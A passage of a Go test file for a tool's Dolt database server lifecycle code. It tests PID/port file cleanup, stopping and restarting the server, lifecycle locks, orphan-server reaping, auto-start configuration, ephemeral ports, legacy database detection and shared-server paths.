	t.Setenv("BEADS_DOLT_SERVER_PORT", "")

	// Write PID file with dead PID, no port file
	if err := os.WriteFile(pidPath(dir), []byte("99999999"), 0600); err != nil {
		t.Fatal(err)
	}

	state, err := IsRunning(dir)
	if err != nil {
		t.Fatalf("IsRunning error: %v", err)
	}
	if state.Running {
		t.Error("expected Running=false for dead PID with no port file")
	}
	// PID file should be cleaned up
	if _, err := os.Stat(pidPath(dir)); !os.IsNotExist(err) {
		t.Error("expected PID file to be removed")
	}
}

func TestCleanupStateFiles(t *testing.T) {
	dir := t.TempDir()

	// Create all state files
	for _, path := range []string{
		pidPath(dir),
		portPath(dir),
	} {
		if err := os.WriteFile(path, []byte("test"), 0600); err != nil {
			t.Fatal(err)
		}
	}

	cleanupStateFiles(dir)

	for _, path := range []string{
		pidPath(dir),
		portPath(dir),
	} {
		if _, err := os.Stat(path); !os.IsNotExist(err) {
			t.Errorf("expected %s to be removed", filepath.Base(path))
		}
	}
}

// TestStopNotRunningCleansUpStateFiles verifies that calling Stop when the server
// is not running still removes leftover PID/port files, so bd dolt status won't
// report stale state (GH#2670).
func TestStopNotRunningCleansUpStateFiles(t *testing.T) {
	dir := t.TempDir()

	// Create stale PID/port files pointing to a non-existent process
	if err := os.WriteFile(pidPath(dir), []byte("999999999"), 0600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(portPath(dir), []byte("13307"), 0600); err != nil {
		t.Fatal(err)
	}

	// Stop should return ErrServerNotRunning but still clean up files
	err := Stop(dir)
	if !errors.Is(err, ErrServerNotRunning) {
		t.Fatalf("expected ErrServerNotRunning, got: %v", err)
	}

	// Verify state files were cleaned up
	if _, statErr := os.Stat(pidPath(dir)); !os.IsNotExist(statErr) {
		t.Error("PID file should be removed after Stop on dead server")
	}
	if _, statErr := os.Stat(portPath(dir)); !os.IsNotExist(statErr) {
		t.Error("port file should be removed after Stop on dead server")
	}
}

// TestCleanupStateFilesReturnsError verifies that cleanupStateFiles returns
// errors when removal fails for reasons other than NotExist (e.g., permission denied).
func TestCleanupStateFilesReturnsError(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("chmod not effective on Windows")
	}
	dir := t.TempDir()

	// Create a PID file then make the directory read-only so removal fails.
	if err := os.WriteFile(pidPath(dir), []byte("12345"), 0600); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(dir, 0555); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { os.Chmod(dir, 0755) })

	err := cleanupStateFiles(dir)
	if err == nil {
		t.Error("expected error when directory is read-only, got nil")
	}
}

// TestCleanupStateFilesNoFiles verifies cleanupStateFiles returns nil
// when no state files exist (already clean).
func TestCleanupStateFilesNoFiles(t *testing.T) {
	dir := t.TempDir()
	err := cleanupStateFiles(dir)
	if err != nil {
		t.Errorf("expected nil for missing files, got: %v", err)
	}
}

// TestStopNoStateFiles verifies Stop on an empty directory (no PID/port files)
// returns ErrServerNotRunning with no cleanup errors.
func TestStopNoStateFiles(t *testing.T) {
	dir := t.TempDir()
	err := Stop(dir)
	if !errors.Is(err, ErrServerNotRunning) {
		t.Fatalf("expected ErrServerNotRunning, got: %v", err)
	}
	// Should be the pure sentinel since there are no files to fail on.
	remaining := IgnoreNotRunning(err)
	if remaining != nil {
		t.Errorf("expected no cleanup errors, got: %v", remaining)
	}
}

func TestStopWaitsForLifecycleLockWhenStopped(t *testing.T) {
	dir := t.TempDir()
	lockF, err := acquireLifecycleLock(dir)
	if err != nil {
		t.Fatal(err)
	}

	done := make(chan error, 1)
	go func() { done <- Stop(dir) }()
	select {
	case err := <-done:
		releaseLifecycleLock(lockF)
		t.Fatalf("Stop returned while lifecycle lock was held: %v", err)
	case <-time.After(100 * time.Millisecond):
	}
	releaseLifecycleLock(lockF)

	select {
	case err := <-done:
		if !errors.Is(err, ErrServerNotRunning) {
			t.Fatalf("Stop after lock release = %v, want ErrServerNotRunning", err)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("Stop did not resume after lifecycle lock release")
	}
}

func TestEnsureRunningDetailedWaitsForLifecycleLock(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("USERPROFILE", home)
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	t.Setenv("BEADS_DOLT_AUTO_START", "0")
	config.ResetForTesting()
	t.Cleanup(config.ResetForTesting)

	dir := t.TempDir()
	cfg := configfile.DefaultConfig()
	cfg.Backend = configfile.BackendDolt
	cfg.DoltMode = configfile.DoltModeServer
	cfg.DoltServerPort = 1
	if err := cfg.Save(dir); err != nil {
		t.Fatal(err)
	}
	lockF, err := acquireLifecycleLock(dir)
	if err != nil {
		t.Fatal(err)
	}
	done := make(chan error, 1)
	go func() {
		_, _, err := EnsureRunningDetailed(dir)
		done <- err
	}()
	select {
	case err := <-done:
		releaseLifecycleLock(lockF)
		t.Fatalf("EnsureRunningDetailed returned while lifecycle lock was held: %v", err)
	case <-time.After(100 * time.Millisecond):
	}
	releaseLifecycleLock(lockF)
	select {
	case err := <-done:
		if err == nil {
			t.Fatal("EnsureRunningDetailed unexpectedly succeeded against disabled external server")
		}
	case <-time.After(2 * time.Second):
		t.Fatal("EnsureRunningDetailed did not resume after lifecycle lock release")
	}
}

// TestStopNotRunningWithCleanupError verifies that Stop returns both the
// sentinel and cleanup errors when the server is not running but state
// files can't be removed.
func TestStopNotRunningWithCleanupError(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("chmod not effective on Windows")
	}
	dir := t.TempDir()

	// Create stale PID file, then make dir read-only.
	if err := os.WriteFile(pidPath(dir), []byte("999999999"), 0600); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(dir, 0555); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { os.Chmod(dir, 0755) })

	err := Stop(dir)
	if !errors.Is(err, ErrServerNotRunning) {
		t.Fatalf("expected ErrServerNotRunning in error, got: %v", err)
	}
	// Should also contain the cleanup error.
	remaining := IgnoreNotRunning(err)
	if remaining == nil {
		t.Error("expected cleanup error to be preserved, got nil")
	}
}

func TestRestartPreservesStoppedCleanupError(t *testing.T) {
	if runtime.GOOS == "windows" {
		t.Skip("chmod not effective on Windows")
	}
	dir := t.TempDir()
	if err := os.WriteFile(lockPath(dir), nil, 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(pidPath(dir), []byte("999999999"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.Chmod(dir, 0o555); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = os.Chmod(dir, 0o755) })

	_, err := Restart(dir)
	if err == nil {
		t.Fatal("Restart succeeded despite stale-state cleanup failure")
	}
	if !strings.Contains(err.Error(), "stopping Dolt server for restart") {
		t.Fatalf("Restart error = %v, want preserved stop cleanup failure", err)
	}
}

func TestKillStaleServersPreservesOtherRepoServers(t *testing.T) {
	t.Setenv("BEADS_DOLT_AUTO_START", "") // ensure auto-start guard doesn't short-circuit
	dir := t.TempDir()
	canonicalPID := 111
	sameRepoOrphanPID := 222
	otherRepoPID := 333

	if err := os.WriteFile(pidPath(dir), []byte(strconv.Itoa(canonicalPID)), 0600); err != nil {
		t.Fatal(err)
	}

	var killed []int
	got, err := killStaleServersForDir(
		dir,
		[]int{canonicalPID, sameRepoOrphanPID, otherRepoPID},
		func(pid int, doltDir string) bool {
			if doltDir != ResolveDoltDir(dir) {
				t.Fatalf("unexpected dolt dir: got %q want %q", doltDir, ResolveDoltDir(dir))
			}
			return pid == canonicalPID || pid == sameRepoOrphanPID
		},
		func(pid int) error {
			killed = append(killed, pid)
			return nil
		},
	)
	if err != nil {
		t.Fatalf("killStaleServersForDir error: %v", err)
	}
	if len(got) != 1 || got[0] != sameRepoOrphanPID {
		t.Fatalf("killed=%v, want [%d]", got, sameRepoOrphanPID)
	}
	if len(killed) != 1 || killed[0] != sameRepoOrphanPID {
		t.Fatalf("kill callback got %v, want [%d]", killed, sameRepoOrphanPID)
	}
}

// TestKillStaleServersReapsOrphanUnderAmbientServerPort is the regression gate
// for the ResolveServerModeIgnoringPortEnv carve-out. killStaleServersForDir
// must keep reaping a same-repo orphan (GH#2430) even when an ambient
// BEADS_DOLT_SERVER_PORT is set: without the carve-out the port var makes the
// dir resolve external, the kill path treats the server as somebody else's and
// declines to reap, and GH#2430 silently regresses.
//
// The existing TestKillStaleServersPreservesOtherRepoServers does not cover
// this -- it never sets the variable, so it only catches the regression on a
// host that happens to export one.
func TestKillStaleServersReapsOrphanUnderAmbientServerPort(t *testing.T) {
	t.Setenv("BEADS_DOLT_AUTO_START", "")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "3308")
	t.Setenv("BEADS_DOLT_PORT", "")

	dir := t.TempDir()
	canonicalPID := 111
	sameRepoOrphanPID := 222
	otherRepoPID := 333

	if err := os.WriteFile(pidPath(dir), []byte(strconv.Itoa(canonicalPID)), 0600); err != nil {
		t.Fatal(err)
	}

	var killed []int
	got, err := killStaleServersForDir(
		dir,
		[]int{canonicalPID, sameRepoOrphanPID, otherRepoPID},
		func(pid int, _ string) bool {
			return pid == canonicalPID || pid == sameRepoOrphanPID
		},
		func(pid int) error {
			killed = append(killed, pid)
			return nil
		},
	)
	if err != nil {
		t.Fatalf("killStaleServersForDir error: %v", err)
	}
	if len(got) != 1 || got[0] != sameRepoOrphanPID {
		t.Fatalf("killed=%v, want [%d] -- an ambient BEADS_DOLT_SERVER_PORT must not stop the orphan reap (GH#2430)", got, sameRepoOrphanPID)
	}
	if len(killed) != 1 || killed[0] != sameRepoOrphanPID {
		t.Fatalf("kill callback got %v, want [%d]", killed, sameRepoOrphanPID)
	}
}

func TestKillStaleServersWithoutCanonicalPIDIsNoop(t *testing.T) {
	// Without a PID file, beads has no record of starting a server.
	// killStaleServersForDir should be a no-op to avoid killing
	// externally-managed servers (systemd, other repos, etc).
	dir := t.TempDir()
	sameRepoOrphanPID := 222
	otherRepoPID := 333

	var killed []int
	got, err := killStaleServersForDir(
		dir,
		[]int{sameRepoOrphanPID, otherRepoPID},
		func(pid int, _ string) bool {
			return pid == sameRepoOrphanPID
		},
		func(pid int) error {
			killed = append(killed, pid)
			return nil
		},
	)
	if err != nil {
		t.Fatalf("killStaleServersForDir error: %v", err)
	}
	if len(got) != 0 {
		t.Fatalf("killed=%v, want [] (no PID file means nothing is stale)", got)
	}
	if len(killed) != 0 {
		t.Fatalf("kill callback got %v, want [] (no PID file means nothing is stale)", killed)
	}
}

func TestKillStaleServersSkipsExplicitPort(t *testing.T) {
	// When metadata.json has an explicit port, the server is externally
	// managed and killStaleServersForDir should be a complete no-op.
	dir := t.TempDir()

	// Write a metadata.json with an explicit port
	metadataPath := filepath.Join(dir, "metadata.json")
	if err := os.WriteFile(metadataPath, []byte(`{"dolt_server_port": 3307}`), 0600); err != nil {
		t.Fatal(err)
	}

	// Write a PID file (would normally trigger stale cleanup)
	canonicalPID := 111
	if err := os.WriteFile(pidPath(dir), []byte(strconv.Itoa(canonicalPID)), 0600); err != nil {
		t.Fatal(err)
	}

	orphanPID := 222
	var killed []int
	got, err := killStaleServersForDir(
		dir,
		[]int{canonicalPID, orphanPID},
		func(pid int, _ string) bool { return true },
		func(pid int) error {
			killed = append(killed, pid)
			return nil
		},
	)
	if err != nil {
		t.Fatalf("killStaleServersForDir error: %v", err)
	}
	if len(got) != 0 {
		t.Fatalf("killed=%v, want [] (explicit port = externally managed)", got)
	}
}

func TestKillStaleServersSkipsAutoStartDisabled(t *testing.T) {
	// When BEADS_DOLT_AUTO_START=0, the server is externally managed
	// and killStaleServersForDir should be a complete no-op.
	dir := t.TempDir()
	t.Setenv("BEADS_DOLT_AUTO_START", "0")

	// Write a PID file
	canonicalPID := 111
	if err := os.WriteFile(pidPath(dir), []byte(strconv.Itoa(canonicalPID)), 0600); err != nil {
		t.Fatal(err)
	}

	orphanPID := 222
	var killed []int
	got, err := killStaleServersForDir(
		dir,
		[]int{canonicalPID, orphanPID},
		func(pid int, _ string) bool { return true },
		func(pid int) error {
			killed = append(killed, pid)
			return nil
		},
	)
	if err != nil {
		t.Fatalf("killStaleServersForDir error: %v", err)
	}
	if len(got) != 0 {
		t.Fatalf("killed=%v, want [] (auto-start disabled = externally managed)", got)
	}
}

func TestIsAutoStartDisabled(t *testing.T) {
	tests := []struct {
		envVal string
		want   bool
	}{
		// strconv.ParseBool falsy values → disabled
		{"0", true},
		{"f", true},
		{"F", true},
		{"false", true},
		{"FALSE", true},
		{"False", true},
		// backward-compat "off" (case-insensitive) → disabled
		{"off", true},
		{"OFF", true},
		{"Off", true},
		// whitespace-trimmed falsy values → disabled
		{" 0 ", true},
		{" false ", true},
		{"\toff\n", true},
		// whitespace-trimmed truthy value → enabled (not disabled)
		{" true ", false},
		// strconv.ParseBool truthy values → enabled (not disabled)
		{"1", false},
		{"t", false},
		{"T", false},
		{"true", false},
		{"TRUE", false},
		{"True", false},
		// empty / unset → enabled (not disabled)
		{"", false},
		// unrecognized values → enabled (fail-open, not disabled)
		{"no", false},
		{"disabled", false},
		{"nope", false},
	}
	for _, tt := range tests {
		t.Run("env="+tt.envVal, func(t *testing.T) {
			t.Setenv("BEADS_DOLT_AUTO_START", tt.envVal)
			if got := IsAutoStartDisabled(); got != tt.want {
				t.Errorf("IsAutoStartDisabled() = %v, want %v", got, tt.want)
			}
		})
	}
}

// TestIsAutoStartDisabled_Sources verifies that disable is OR-ed across
// env and config: either source can independently disable auto-start, and
// there is no way to force-enable via one source when the other says disabled.
func TestIsAutoStartDisabled_Sources(t *testing.T) {
	// Initialize config so config.Set/GetString works.
	t.Chdir(t.TempDir())
	if err := config.Initialize(); err != nil {
		t.Fatalf("config.Initialize: %v", err)
	}

	tests := []struct {
		name string
		env  string
		cfg  string
		want bool
	}{
		{"env_disabled_config_enabled", "0", "true", true},  // env wins
		{"env_empty_config_disabled", "", "false", true},    // config kicks in
		{"env_empty_config_off", "", "off", true},           // config "off" works
		{"env_empty_config_OFF", "", "OFF", true},           // config case-insensitive
		{"env_empty_config_0", "", "0", true},               // config "0"
		{"env_enabled_config_disabled", "1", "false", true}, // config still disables; env can't force-enable
		{"both_empty", "", "", false},                       // neither set
		{"env_off_config_true", "off", "true", true},        // env wins
		// config with ParseBool-expanded values
		{"env_empty_config_f", "", "f", true},  // config "f"
		{"env_empty_config_F", "", "F", true},  // config "F"
		{"env_t_config_empty", "t", "", false}, // env truthy, config unset
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Setenv("BEADS_DOLT_AUTO_START", tt.env)
			config.Set("dolt.auto-start", tt.cfg)
			defer config.Set("dolt.auto-start", "")
			if got := IsAutoStartDisabled(); got != tt.want {
				t.Errorf("IsAutoStartDisabled() = %v, want %v (env=%q, cfg=%q)",
					got, tt.want, tt.env, tt.cfg)
			}
		})
	}
}

func TestIgnoreNotRunning(t *testing.T) {
	cleanupErr := errors.New("permission denied")

	tests := []struct {
		name    string
		err     error
		wantNil bool
		wantMsg string
	}{
		{"nil", nil, true, ""},
		{"pure_sentinel", ErrServerNotRunning, true, ""},
		{"joined_sentinel_nil", errors.Join(ErrServerNotRunning, nil), true, ""},
		{"joined_sentinel_cleanup", errors.Join(ErrServerNotRunning, cleanupErr), false, "permission denied"},
		{"unrelated_error", errors.New("connection refused"), false, "connection refused"},
		{"single_wrapped_sentinel", fmt.Errorf("stop: %w", ErrServerNotRunning), true, ""},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := IgnoreNotRunning(tt.err)
			if tt.wantNil {
				if got != nil {
					t.Errorf("IgnoreNotRunning() = %v, want nil", got)
				}
			} else {
				if got == nil {
					t.Fatal("IgnoreNotRunning() = nil, want error")
				}
				if !strings.Contains(got.Error(), tt.wantMsg) {
					t.Errorf("IgnoreNotRunning() = %q, want containing %q", got, tt.wantMsg)
				}
			}
		})
	}
}

func TestFlushWorkingSetUnreachable(t *testing.T) {
	// FlushWorkingSet should return an error when the server is not reachable.
	err := FlushWorkingSet("127.0.0.1", 19998)
	if err == nil {
		t.Error("expected error when server is unreachable")
	}
	if !strings.Contains(err.Error(), "not reachable") {
		t.Errorf("expected 'not reachable' in error, got: %v", err)
	}
}

func TestIsDoltProcessDeadPID(t *testing.T) {
	// A non-existent PID should return false (ps will fail)
	if isDoltProcess(99999999) {
		t.Error("expected isDoltProcess to return false for dead PID")
	}
}

func TestIsDoltProcessSelf(t *testing.T) {
	// Our own process is not a dolt sql-server, so should return false
	if isDoltProcess(os.Getpid()) {
		t.Error("expected isDoltProcess to return false for non-dolt process")
	}
}

// --- Ephemeral port tests ---

func TestDefaultConfigReturnsZeroForStandalone(t *testing.T) {
	// DefaultConfig must return port 0 for standalone mode (no configured
	// port source). Start() will allocate an ephemeral port from the OS,
	// giving each project a unique port without hash collisions (GH#2098).
	t.Setenv("GT_ROOT", "")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "")
	isolateUserConfig(t)

	dir := t.TempDir()
	cfg := DefaultConfig(dir)
	if cfg.Port != 0 {
		t.Errorf("DefaultConfig should return port 0 (ephemeral) for standalone, got %d",
			cfg.Port)
	}
}

func TestDefaultConfigEnvVarOverridesEphemeral(t *testing.T) {
	// Explicit env var should always take precedence over ephemeral.
	t.Setenv("BEADS_DOLT_SERVER_PORT", "15000")
	dir := t.TempDir()
	cfg := DefaultConfig(dir)
	if cfg.Port != 15000 {
		t.Errorf("expected env var port 15000, got %d", cfg.Port)
	}
}

func TestDefaultConfigPortFileTakesPrecedence(t *testing.T) {
	// Port file (written by Start) should take precedence over ephemeral.
	t.Setenv("GT_ROOT", "")
	t.Setenv("BEADS_DOLT_SERVER_PORT", "")
	isolateUserConfig(t)

	dir := t.TempDir()
	if err := writePortFile(dir, 14567); err != nil {
		t.Fatal(err)
	}
	cfg := DefaultConfig(dir)
	if cfg.Port != 14567 {
		t.Errorf("expected port file port 14567, got %d", cfg.Port)
	}
}

func TestReadPortFile_Empty(t *testing.T) {
	// ReadPortFile on a directory with no port file should return 0.
	dir := t.TempDir()
	if p := ReadPortFile(dir); p != 0 {
		t.Errorf("expected 0 for missing port file, got %d", p)
	}
}

func TestReadPortFile_Valid(t *testing.T) {
	dir := t.TempDir()
	if err := writePortFile(dir, 12345); err != nil {
		t.Fatal(err)
	}
	if p := ReadPortFile(dir); p != 12345 {
		t.Errorf("expected 12345, got %d", p)
	}
}

// TestReadPortFile_IgnoresConfigYaml verifies that ReadPortFile only reads
// the port file, NOT config.yaml. This is the crux of the GH#2336 fix:
// bd init uses ReadPortFile instead of DefaultConfig to avoid inheriting
// another project's port from config.yaml or global config.
func TestReadPortFile_IgnoresConfigYaml(t *testing.T) {
	dir := t.TempDir()

	// Write a config.yaml with a dolt port (simulating another project's config)
	configPath := filepath.Join(dir, "config.yaml")
	if err := os.WriteFile(configPath, []byte("dolt:\n  port: 9999\n"), 0600); err != nil {
		t.Fatal(err)
	}

	// ReadPortFile must return 0 — it should ONLY read the port file,
	// not config.yaml. This prevents cross-project leakage during init.
	if p := ReadPortFile(dir); p != 0 {
		t.Errorf("ReadPortFile should ignore config.yaml, got port %d", p)
	}
}

// --- Pre-v56 dolt database detection tests (GH#2137) ---

func TestIsPreV56DoltDir_NoMarker(t *testing.T) {
	doltDir := t.TempDir()
	dotDolt := filepath.Join(doltDir, ".dolt")
	if err := os.MkdirAll(dotDolt, 0750); err != nil {
		t.Fatal(err)
	}
	// .dolt/ exists but no .bd-dolt-ok marker → pre-v56
	if !IsPreV56DoltDir(doltDir) {
		t.Error("expected pre-v56 detection when .dolt/ exists without marker")
	}
}

func TestIsPreV56DoltDir_WithMarker(t *testing.T) {
	doltDir := t.TempDir()
	dotDolt := filepath.Join(doltDir, ".dolt")
	if err := os.MkdirAll(dotDolt, 0750); err != nil {
		t.Fatal(err)
	}
	// Write the marker
	if err := os.WriteFile(filepath.Join(doltDir, bdDoltMarker), []byte("ok\n"), 0600); err != nil {
		t.Fatal(err)
	}
	if IsPreV56DoltDir(doltDir) {
		t.Error("expected NOT pre-v56 when marker exists")
	}
}

func TestIsPreV56DoltDir_NoDotDolt(t *testing.T) {
	doltDir := t.TempDir()
	// No .dolt/ at all → not pre-v56 (nothing to recover)
	if IsPreV56DoltDir(doltDir) {
		t.Error("expected NOT pre-v56 when .dolt/ doesn't exist")
	}
}

func TestEnsureDoltInit_SeedsMarker(t *testing.T) {
	doltDir := t.TempDir()
	dotDolt := filepath.Join(doltDir, ".dolt", "noms")
	if err := os.MkdirAll(dotDolt, 0750); err != nil {
		t.Fatal(err)
	}
	// No marker → simulates existing database

	// ensureDoltInit should seed the marker (non-destructive)
	if err := ensureDoltInit(doltDir); err != nil {
		t.Fatal(err)
	}

	// After seeding, should no longer be detected as pre-v56
	if IsPreV56DoltDir(doltDir) {
		t.Error("expected marker to be seeded for existing database")
	}

	// .dolt/ should still exist (not deleted)
	if _, err := os.Stat(filepath.Join(doltDir, ".dolt")); os.IsNotExist(err) {
		t.Error("expected .dolt/ to still exist after seeding")
	}
}

func TestMarkDoltDirCompatible(t *testing.T) {
	t.Run("empty path errors", func(t *testing.T) {
		if err := MarkDoltDirCompatible(""); err == nil {
			t.Fatal("expected empty path to error")
		}
	})

	t.Run("missing dot-dolt is noop", func(t *testing.T) {
		doltDir := t.TempDir()
		if err := MarkDoltDirCompatible(doltDir); err != nil {
			t.Fatalf("MarkDoltDirCompatible: %v", err)
		}
		if _, err := os.Stat(filepath.Join(doltDir, bdDoltMarker)); !os.IsNotExist(err) {
			t.Fatalf("marker should not be created without .dolt/, stat err=%v", err)
		}
	})

	t.Run("dot-dolt file errors", func(t *testing.T) {
		doltDir := t.TempDir()
		if err := os.WriteFile(filepath.Join(doltDir, ".dolt"), []byte("not a dir"), 0600); err != nil {
			t.Fatal(err)
		}
		if err := MarkDoltDirCompatible(doltDir); err == nil {
			t.Fatal("expected .dolt file to error")
		}
	})

	t.Run("writes missing marker", func(t *testing.T) {
		doltDir := t.TempDir()
		if err := os.MkdirAll(filepath.Join(doltDir, ".dolt"), 0750); err != nil {
			t.Fatal(err)
		}
		if err := MarkDoltDirCompatible(doltDir); err != nil {
			t.Fatalf("MarkDoltDirCompatible: %v", err)
		}
		got, err := os.ReadFile(filepath.Join(doltDir, bdDoltMarker))
		if err != nil {
			t.Fatalf("reading marker: %v", err)
		}
		if string(got) != "ok\n" {
			t.Fatalf("marker content = %q, want %q", string(got), "ok\n")
		}
		if IsPreV56DoltDir(doltDir) {
			t.Fatal("marked dolt dir should not report as pre-v56")
		}
	})

	t.Run("existing marker is preserved", func(t *testing.T) {
		doltDir := t.TempDir()
		if err := os.MkdirAll(filepath.Join(doltDir, ".dolt"), 0750); err != nil {
			t.Fatal(err)
		}
		markerPath := filepath.Join(doltDir, bdDoltMarker)
		if err := os.WriteFile(markerPath, []byte("custom\n"), 0600); err != nil {
			t.Fatal(err)
		}
		if err := MarkDoltDirCompatible(doltDir); err != nil {
			t.Fatalf("MarkDoltDirCompatible: %v", err)
		}
		got, err := os.ReadFile(markerPath)
		if err != nil {
			t.Fatalf("reading marker: %v", err)
		}
		if string(got) != "custom\n" {
			t.Fatalf("existing marker content = %q, want %q", string(got), "custom\n")
		}
	})

	t.Run("marker directory is preserved", func(t *testing.T) {
		doltDir := t.TempDir()
		if err := os.MkdirAll(filepath.Join(doltDir, ".dolt"), 0750); err != nil {
			t.Fatal(err)
		}
		markerPath := filepath.Join(doltDir, bdDoltMarker)
		if err := os.MkdirAll(markerPath, 0750); err != nil {
			t.Fatal(err)
		}
		if err := MarkDoltDirCompatible(doltDir); err != nil {
			t.Fatalf("MarkDoltDirCompatible: %v", err)
		}
		if info, err := os.Stat(markerPath); err != nil {
			t.Fatalf("stat marker path: %v", err)
		} else if !info.IsDir() {
			t.Fatal("existing marker path should be preserved as-is")
		}
	})
}

func TestRecoverPreV56DoltDir(t *testing.T) {
	doltDir := t.TempDir()
	dotDolt := filepath.Join(doltDir, ".dolt", "noms")
	if err := os.MkdirAll(dotDolt, 0750); err != nil {
		t.Fatal(err)
	}
	// Write a sentinel file to verify deletion
	sentinel := filepath.Join(doltDir, ".dolt", "sentinel.txt")
	if err := os.WriteFile(sentinel, []byte("old data"), 0600); err != nil {
		t.Fatal(err)
	}

	// RecoverPreV56DoltDir should remove the old .dolt/ and reinitialize
	recovered, err := RecoverPreV56DoltDir(doltDir)
	if err != nil {
		// dolt might not be installed; check if .dolt/ was at least removed
		if _, statErr := os.Stat(sentinel); !os.IsNotExist(statErr) {
			t.Error("expected old .dolt/ contents to be removed during recovery")
		}
		// Same two causes as TestEnsureDoltInit_WritesMarker's skip: dolt
		// absent, or no dolt identity under the redirected HOME.
		t.Skipf("recovery partially completed (dolt not installed, or no dolt identity in HOME=%q): %v", os.Getenv("HOME"), err)
	}
	if !recovered {
		t.Error("expected recovery to be performed")
	}

	// Old sentinel should be gone
	if _, err := os.Stat(sentinel); !os.IsNotExist(err) {
		t.Error("expected old .dolt/ contents to be removed during recovery")
	}
}

func TestRecoverPreV56DoltDir_WithMarker(t *testing.T) {
	doltDir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(doltDir, ".dolt"), 0750); err != nil {
		t.Fatal(err)
	}
	// Write marker → should NOT recover
	if err := os.WriteFile(filepath.Join(doltDir, bdDoltMarker), []byte("ok\n"), 0600); err != nil {
		t.Fatal(err)
	}

	recovered, err := RecoverPreV56DoltDir(doltDir)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if recovered {
		t.Error("expected no recovery when marker exists")
	}
}

func TestRecoverPreV56DoltDir_NoDotDolt(t *testing.T) {
	doltDir := t.TempDir()
	// No .dolt/ at all → should NOT recover

	recovered, err := RecoverPreV56DoltDir(doltDir)
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if recovered {
		t.Error("expected no recovery when .dolt/ doesn't exist")
	}
}

func TestEnsureDoltInit_WritesMarker(t *testing.T) {
	doltDir := t.TempDir()
	// Fresh init — no .dolt/ yet

	// ensureDoltInit should create .dolt/ and write the marker
	err := ensureDoltInit(doltDir)
	if err != nil {
		// dolt is absent, or the environment has no dolt identity for it to
		// author the init commit with. TestMain configures one inside the
		// isolated HOME; see configureDoltIdentity in testmain_test.go.
		t.Skipf("dolt init failed (dolt not installed, or no dolt identity in HOME=%q): %v", os.Getenv("HOME"), err)
	}

	markerPath := filepath.Join(doltDir, bdDoltMarker)
	if _, err := os.Stat(markerPath); os.IsNotExist(err) {
		t.Error("expected .bd-dolt-ok marker to be written after successful dolt init")
	}
}

// --- Shared Server Mode Tests (GH#2377) ---

func TestIsSharedServerMode_Default(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "")
	config.ResetForTesting()
	if IsSharedServerMode() {
		t.Error("expected per-project mode by default")
	}
}

func TestIsSharedServerMode_EnvVar1(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "1")
	if !IsSharedServerMode() {
		t.Error("expected shared server mode with BEADS_DOLT_SHARED_SERVER=1")
	}
}

func TestIsSharedServerMode_EnvVarTrue(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "true")
	if !IsSharedServerMode() {
		t.Error("expected shared server mode with BEADS_DOLT_SHARED_SERVER=true")
	}
}

func TestIsSharedServerMode_EnvVarTRUE(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "TRUE")
	if !IsSharedServerMode() {
		t.Error("expected shared server mode with BEADS_DOLT_SHARED_SERVER=TRUE (case-insensitive)")
	}
}

func TestIsSharedServerMode_EnvVar0(t *testing.T) {
	t.Setenv("BEADS_DOLT_SHARED_SERVER", "0")
	config.ResetForTesting()
	if IsSharedServerMode() {
		t.Error("expected per-project mode with BEADS_DOLT_SHARED_SERVER=0")
	}
}

func TestSharedServerDir(t *testing.T) {
	dir, err := SharedServerDir()
	if err != nil {
		t.Fatalf("SharedServerDir: %v", err)
	}
	home, _ := os.UserHomeDir()
	expected := filepath.Join(home, ".beads", "shared-server")
	if dir != expected {
		t.Errorf("SharedServerDir = %q, want %q", dir, expected)
	}
	info, err := os.Stat(dir)
	if err != nil || !info.IsDir() {
		t.Errorf("expected directory to exist: %s", dir)
	}
}

func TestSharedDoltDir(t *testing.T) {
	dir, err := SharedDoltDir()
	if err != nil {
		t.Fatalf("SharedDoltDir: %v", err)
	}
	home, _ := os.UserHomeDir()
	expected := filepath.Join(home, ".beads", "shared-server", "dolt")
	if dir != expected {
		t.Errorf("SharedDoltDir = %q, want %q", dir, expected)
	}
	info, err := os.Stat(dir)
	if err != nil || !info.IsDir() {
		t.Errorf("expected directory to exist: %s", dir)
	}
}

func TestSharedServerDir_EnvOverride(t *testing.T) {
	tmp := t.TempDir()
	t.Setenv("BEADS_SHARED_SERVER_DIR", tmp)
	dir, err := SharedServerDir()
	if err != nil {
		t.Fatalf("SharedServerDir: %v", err)
	}
	if dir != tmp {
		t.Errorf("SharedServerDir = %q, want %q (from BEADS_SHARED_SERVER_DIR)", dir, tmp)
	}
}

func TestSharedServerPath_EnvOverrideDoesNotCreateDirectory(t *testing.T) {
	dir := filepath.Join(t.TempDir(), "not-created")
	t.Setenv("BEADS_SHARED_SERVER_DIR", dir)

	got, err := SharedServerPath()
	if err != nil {
		t.Fatalf("SharedServerPath: %v", err)
	}
	if got != dir {
		t.Fatalf("SharedServerPath = %q, want %q", got, dir)
	}
	if _, err := os.Stat(dir); !os.IsNotExist(err) {
		t.Fatalf("SharedServerPath created or touched %q: stat error = %v", dir, err)
	}
}

func TestSharedDoltDir_EnvOverride(t *testing.T) {
	tmp := t.TempDir()
	t.Setenv("BEADS_SHARED_SERVER_DIR", tmp)
	dir, err := SharedDoltDir()
	if err != nil {
